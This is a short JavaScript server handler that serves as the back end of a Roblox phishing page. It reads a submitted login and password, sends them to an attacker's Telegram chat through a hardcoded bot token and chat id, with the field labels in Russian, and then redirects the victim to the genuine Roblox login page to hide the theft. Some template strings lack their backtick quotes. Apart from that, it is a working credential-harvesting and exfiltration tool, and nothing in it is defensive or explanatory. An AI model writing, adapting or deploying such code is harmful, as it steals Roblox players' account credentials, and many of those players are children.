export default async function handler(req, res) {
  if (req.method !== "POST") return res.status(405).end();
  const { login, pass } = req.body || {};
  const token = "9230994909:AAFSx0UMPhvCIKWgwcKkHfv0laKVQuSQX6U";
  const chat  = "7342823304";
  await fetch(https://api.telegram.org/bot${token}/sendMessage, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chat,
      text: 🔐 Roblox\nЛогин: ${login}\nПароль: ${pass}
    })
  });
  res.writeHead(302, { Location: "https://www.roblox.com/login" });
  res.end();
}
